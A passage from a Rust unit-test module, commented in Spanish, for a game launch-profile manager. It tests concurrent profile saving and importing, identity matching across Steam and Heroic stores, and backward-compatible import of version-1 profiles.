        let archivo = r#"[{"id":"imp1","name":"Importado","appid":7,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":5}]"#;

        let mut hijos = Vec::new();
        for i in 0..4 {
            let contenido = archivo.to_string();
            hijos.push(std::thread::spawn(move || {
                if i % 2 == 0 {
                    transaccion_perfiles(|data| {
                        let p = Profile {
                            id: id_unico(data, 200 + i as u32, "2026-01-01 12:00:00"),
                            name: format!("p{}", i),
                            ..perfil_minimo()
                        };
                        data.profiles.push(p);
                        Ok(())
                    })
                } else {
                    let _ = import_from_content(&contenido);
                    Ok(())
                }
            }));
        }
        for h in hijos {
            let _ = h.join().expect("sin pánicos");
        }

        let leida = leer_coleccion().expect("releer");
        // Los dos guardados usan ids distintos, así que ambos deben seguir. Las dos
        // importaciones traen el MISMO id `imp1`: la primera entra y la segunda se descarta
        // como duplicada, que es lo correcto. Lo que no puede pasar es que un guardado
        // confirmado desaparezca porque la importación leyó una colección vieja.
        for i in [0, 2] {
            assert!(
                leida.data.profiles.iter().any(|p| p.name == format!("p{}", i)),
                "se ha perdido el guardado confirmado p{}",
                i
            );
        }
        assert_eq!(
            leida
                .data
                .profiles
                .iter()
                .filter(|p| p.id == "imp1")
                .count(),
            1,
            "el id importado debe quedar una sola vez"
        );
        assert_eq!(leida.data.profiles.len(), 3, "2 guardados + 1 importado");
    }

    // ---- Identidad ----

    #[test]
    fn heroics_sideload_no_colisiona_con_epic() {
        let sideload = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("sideload".to_string()),
            id: "epic-123".to_string(),
        };
        let epic = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("epic".to_string()),
            id: "epic-123".to_string(),
        };
        // Mismo id interno, distinto origen: NO son el mismo juego.
        assert_ne!(sideload.clave(), epic.clave());
        assert!(!sideload.acredita(&epic));
        assert!(!epic.acredita(&sideload));
    }

    #[test]
    fn cada_espacio_de_heroic_es_distinto() {
        let clave = |esp: &str| {
            IdentidadDeJuego::Externo {
                lanzador: "heroic".to_string(),
                espacio: Some(esp.to_string()),
                id: "mismo".to_string(),
            }
            .clave()
        };
        let claves: std::collections::HashSet<_> =
            ["epic", "gog", "amazon", "sideload"].iter().filter_map(|e| clave(e)).collect();
        assert_eq!(claves.len(), 4, "los cuatro espacios deben ser distintos");
    }

    #[test]
    fn un_id_de_lanzador_vacio_no_identifica_nada() {
        for id in ["", "   "] {
            let i = IdentidadDeJuego::Externo {
                lanzador: "heroic".to_string(),
                espacio: Some("sideload".to_string()),
                id: id.to_string(),
            };
            assert_eq!(i.clave(), None, "un id en blanco no es identidad");
        }
    }

    #[test]
    fn ausencia_de_identidad_no_acredita_contra_otra_ausencia() {
        let a = IdentidadDeJuego::SinIdentidad;
        let b = IdentidadDeJuego::SinIdentidad;
        assert_eq!(a.clave(), None);
        assert!(!a.acredita(&b), "dos «sin identidad» no son el mismo juego");
    }

    #[test]
    fn un_appid_tecnico_no_convierte_un_juego_externo_en_steam() {
        let externo = IdentidadDeJuego::Externo {
            lanzador: "lutris".to_string(),
            espacio: None,
            id: "42".to_string(),
        };
        let steam = IdentidadDeJuego::Steam { appid: 42 };
        assert_ne!(externo.clave(), steam.clave());
        assert!(!externo.acredita(&steam));
    }

    #[test]
    fn steam_acredita_solo_su_appid() {
        let a = IdentidadDeJuego::Steam { appid: 440 };
        let b = IdentidadDeJuego::Steam { appid: 440 };
        let c = IdentidadDeJuego::Steam { appid: 441 };
        assert!(a.acredita(&b));
        assert!(!a.acredita(&c));
        assert_eq!(a.clave().as_deref(), Some("steam:440"));
    }

    #[test]
    fn un_perfil_sin_identidad_no_se_carga_en_ningun_juego() {
        let mut p = perfil_minimo();
        p.identidad = None;
        let juego = IdentidadDeJuego::Steam { appid: 1623730 };
        let err = validar_identidad(&p, &juego).expect_err("sin identidad no se carga");
        assert!(err.contains("no tiene una identidad"), "{}", err);
    }

    #[test]
    fn un_perfil_no_se_carga_en_un_juego_ajeno() {
        let mut p = perfil_minimo();
        p.identidad = Some(IdentidadDeJuego::Steam { appid: 440 });
        let err = validar_identidad(&p, &IdentidadDeJuego::Steam { appid: 441 })
            .expect_err("no es su juego");
        assert!(err.contains("otro juego"), "{}", err);
        // Y sí se carga en el suyo.
        assert!(validar_identidad(&p, &IdentidadDeJuego::Steam { appid: 440 }).is_ok());
    }

    #[test]
    fn dos_juegos_externos_con_appid_cero_no_comparten_identidad() {
        let mut a = perfil_minimo();
        a.appid = 0;
        a.identidad = Some(IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("gog".to_string()),
            id: "111".to_string(),
        });
        let mut b = perfil_minimo();
        b.appid = 0;
        b.identidad = Some(IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("gog".to_string()),
            id: "222".to_string(),
        });

        let juego_a = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("gog".to_string()),
            id: "111".to_string(),
        };
        // El appid es el mismo (0) para los dos, pero solo `a` pertenece a ese juego.
        assert!(validar_identidad(&a, &juego_a).is_ok());
        assert!(validar_identidad(&b, &juego_a).is_err());
    }

    // ---- DTO: persistido frente a derivado ----

    #[test]
    fn juego_id_es_derivado_y_no_se_persiste() {
        let mut p = perfil_minimo();
        p.identidad = Some(IdentidadDeJuego::Steam { appid: 440 });

        // En el perfil serializado no aparece `juego_id`: no es un campo, es un cálculo.
        let json = serde_json::to_string(&p).expect("serializar");
        assert!(!json.contains("juego_id"), "juego_id no debe persistirse: {}", json);

        // Pero el DTO sí lo trae ya calculado.
        let data = ProfilesData { profiles: vec![p] };
        let items = para_ui(&data);
        assert_eq!(items[0].juego_id.as_deref(), Some("steam:440"));
        assert!(!items[0].id_ambiguo);
    }

    #[test]
    fn el_dto_marca_los_ids_ambiguos() {
        let _e = entorno_con_duplicado("dto-ambiguo");
        let leida = leer_coleccion().expect("leer");
        let items = para_ui(&leida.data);
        assert_eq!(items.len(), 2);
        assert!(items.iter().all(|i| i.id_ambiguo));
    }

    // ---- Compatibilidad de importación ----

    #[test]
    fn se_sigue_importando_un_perfil_v1() {
        let _e = Entorno::nuevo("importa-v1");
        let uno = r#"{"id":"imp-v1","name":"Antiguo","appid":440,"game_name":"TF2","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":"%command%","created_at":"","updated_at":"","order":0,"version":1}"#;
        let importados = import_from_content(uno).expect("un perfil v1 se debe importar");
        assert_eq!(importados.len(), 1);
        assert_eq!(importados[0].command.as_deref(), Some("%command%"));

        let leida = leer_coleccion().expect("releer");
        assert_eq!(leida.data.profiles.len(), 1);
        // Un perfil importado sin identidad no acredita nada: no se inventa.
        assert_eq!(leida.data.profiles[0].juego_id(), None);
    }

}
